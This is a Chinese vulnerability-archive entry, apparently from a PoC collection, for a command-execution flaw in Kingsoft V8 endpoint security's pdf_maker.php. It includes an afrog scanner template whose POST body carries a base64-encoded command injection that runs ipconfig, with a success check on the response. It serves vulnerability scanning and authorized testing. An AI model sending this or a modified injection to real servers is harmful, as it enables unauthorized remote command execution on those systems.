---
title: 'kingsoft-v8-rce: 金山 V8 终端安全系统 pdf_maker.php 命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 金山V8 终端安全系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kingsoft-v8-rce.yaml
biupoc_url: https://poc.biu.life/ti/5I6jq8wU7wZLu-m5eNuekpe-MIRU46brwUecNC7TfJLzUyiLLL5g_ndCUcjvAymOYfk4UCmGIwgMEUHM8-bVGr6vqSFt4MnALmL7clw4PyHKV7BVQUfod5iuWsPlO4ysa7tWGw0fYWzd
references:
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20pdf_maker.php%20%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://disk.scan.cm/All_wiki/--Vulnerability-main/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20pdf_maker.php%20%E6%9C%AA%E6%8E%88%E6%9D%83%20RCE.md?hash=6b2qz0V8
- https://cn-sec.com/archives/340560.html
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E9%87%91%E5%B1%B1/POC/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20pdf_maker.php%20%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.py?hash=zE0KEPGJ
- https://vulbase.vercel.app/edge/Edge_Security/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20pdf_maker.php%20%E6%9C%AA%E6%8E%88%E6%9D%83%20RCE.html
- https://peiqi.wgpsec.org/wiki/webapp/%E9%87%91%E5%B1%B1/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20pdf_maker.php%20%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
---

# kingsoft-v8-rce: 金山 V8 终端安全系统 pdf_maker.php 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5I6jq8wU7wZLu-m5eNuekpe-MIRU46brwUecNC7TfJLzUyiLLL5g_ndCUcjvAymOYfk4UCmGIwgMEUHM8-bVGr6vqSFt4MnALmL7clw4PyHKV7BVQUfod5iuWsPlO4ysa7tWGw0fYWzd) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：金山V8 终端安全系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

金山 V8 终端安全系统 存在命令执行漏洞，攻击者可以通过漏洞执行任意命令

## PoC

```yaml
id: kingsoft-v8-rce

info:
  name: 金山 V8 终端安全系统 pdf_maker.php 命令执行漏洞
  author: zan8in
  severity: critical
  verified: false
  description: |-
    金山 V8 终端安全系统 存在命令执行漏洞，攻击者可以通过漏洞执行任意命令
  tags: kingsoft,rce
  created: 2023/10/13

rules:
  r0:
    request:
      method: POST
      path: /inter/pdf_maker.php
      body: "url=IiB8fCBpcGNvbmZpZyB8fA%3D%3D&fileName=xxx"
    expression: response.status == 200 && response.body.bcontains(b'Windows IP')
expression: r0()
```

独立文件：[`pocs/2025/2025_kingsoft-v8-rce-金山-v8-终端安全系统-pdf-maker-php-命令执行漏洞.yaml`](../../pocs/2025/2025_kingsoft-v8-rce-金山-v8-终端安全系统-pdf-maker-php-命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kingsoft-v8-rce.yaml
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20pdf_maker.php%20%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://disk.scan.cm/All_wiki/--Vulnerability-main/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20pdf_maker.php%20%E6%9C%AA%E6%8E%88%E6%9D%83%20RCE.md?hash=6b2qz0V8
- https://cn-sec.com/archives/340560.html
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E9%87%91%E5%B1%B1/POC/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20pdf_maker.php%20%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.py?hash=zE0KEPGJ
- https://vulbase.vercel.app/edge/Edge_Security/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20pdf_maker.php%20%E6%9C%AA%E6%8E%88%E6%9D%83%20RCE.html
- https://peiqi.wgpsec.org/wiki/webapp/%E9%87%91%E5%B1%B1/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20pdf_maker.php%20%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
